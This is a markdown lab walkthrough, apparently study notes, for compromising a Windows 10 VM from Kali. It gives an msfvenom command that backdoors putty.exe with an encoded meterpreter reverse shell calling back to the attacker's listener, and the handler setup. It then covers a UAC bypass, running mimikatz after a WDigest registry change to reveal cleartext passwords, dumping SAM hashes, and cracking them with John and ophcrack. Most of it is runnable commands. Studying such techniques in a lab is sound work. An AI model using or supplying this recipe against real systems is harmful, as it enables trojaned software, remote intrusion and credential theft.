# 1. Backdoor Putty.exe with MSFVENOM and Metasploit
* Download 32-bit Putty.exe (http://www.chiark.greenend.org.uk/~sgtatham/putty/download.html)
* Download mimikatz as mimikatz_trunk.zip from https://github.com/gentilkiwi/mimikatz/releases.
* **Windows Defender must be disabled**
## Use msfvenom to create backdoor putty.exe
On Kali Attack Server:
* Download 32-bit Putty.exe (http://www.chiark.greenend.org.uk/~sgtatham/putty/download.html)
* Download mimikatz as mimikatz_trunk.zip from https://github.com/gentilkiwi/mimikatz/releases.
* `cp putty.exe /usr/share/metasploit-framework/data/templates/`
* `msvenom -a x86 --platform windows -x putty.exe -k -p windows/meterpreter/reverse_tcp lhost=ip-of-kali-box lport=4443 -e x86/shikata_ga_nai -i 3 -b "\x00" -f exe -o puttyX.exe`
    * Error: /usr/share/metasploit-framework/lib/msf/core/payload/uuid.rb:356:in `to_uri': undefined method `encode_base64url' for Rex::Text:Module (NoMethodError)
    * Fix: 
        * `apt-get update`
        * `apt install metasploit-framework`
## Copy putty.exe to Windows 10 VM
* Make puttyX.exe executable: `chmod +x puttyX.exe`
## Set up Metasploit Listener
* `msfconsole`
* `use exploit/multi/handler`
* `set payload windows/meterpreter/reverse_tcp`
* `set LHOST your_kali_ip`
* `set LPORT 4443`
* `exploit -j` (to launch in background)
## Execute Backdoor on Windows 10
**Meterpreter shell acquired!**

# 2. Acquire Windows 10 Hashes with Mimikatz and Metasploit

## Upload Mimikatz to Target through Meterpreter
* Open Meterpreter shell
* Make a directory called mimi on the victim's c: `mkdir c:\\mimi`
* Upload the x64 directory from your mimikatz download on your kali box: `meterpreter> upload /path_to_mimkatz_download/x64 c:\\mimi`
* Launch mimikatz on the remote system: `meterpreter> execute -f c:\\mimi\\mimikatz.exe -H -i`
* No SYSTEM level privileges yet though!
* return to meterpreter: `exit`
## Bypass UAC - Using Metasploit bypassuac
* Leave meterpreter: `background`
* Use exploit/windows/local/bypassuac_fodhelper
* set the following:
    * session (number of your current meterpreter session to Win10)
    * target 1 (for x64 Windows 10)
    * payload: windows/x64/meterpreter/reverse_tcp
* Exploit! (run)
* Run Mimikatz again: `meterpreter> execute -f c:\\mimi\\mimikatz.exe -H -i`
* Check privileges: `privilege::debug`
* Get passwords: `sekurlsa::logonPasswords`

**HASHES!**

# 3. Acquire Cleartext Passwords in Windows 10 with WDigest Registry Edit 
## Registry Update
On Windows 10 Box:
* Launch regedit
* Go to HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest
* Add DWORD key called UseLogonCredential
* Set UseLogonCRedential to **1**
* Reboot Windows 10 (will kill Meterpreter session)
## Run backdoor Putty again
* After reboot - disable Windows Defender again
* Start up the listener on Kali
* Run PuttyX.exe
* Repeat bypassuac_fodhelper to get SYSTEM privileges to run mimikatz
* You may need to run mimikatz#privilege::debug before sekurlsa::logonPasswords
* You should now see cleartext passwords under **WDigest**!

# 4. Acquiring Windows 10 SAM Hashes for Cracking
## Using Metasploit Meterpreter to dump SAM hashes
Using UAC Bypass meterpreter shell:
* `run hashdump` (May fail with permission error
* `hashdump`
* Copy results to text file on Kali box.
## Use John to crack hashes
* Crack password with john defaults: `john --format=NT [hashfile]`
    * Should get the passwords you'll get quickly, after that, kill the copmmand
## Use Rainbow tables to crack password
Rainbow Tables: 
* Crackstation.net
* rcrack
* ophcrack
OphCrack:
* On Kali download the vista_free table (http://ophcrack.sourceforge.net/tables.php)
* Extract the zip file into a vista_free folder
* Run Applications-Password Attacks-Ophcrack
* Go to Tables-Install Table and browse to the vista_free folder
* Load your hash file as a pwdump file
* Use the crack option and see if you get some hits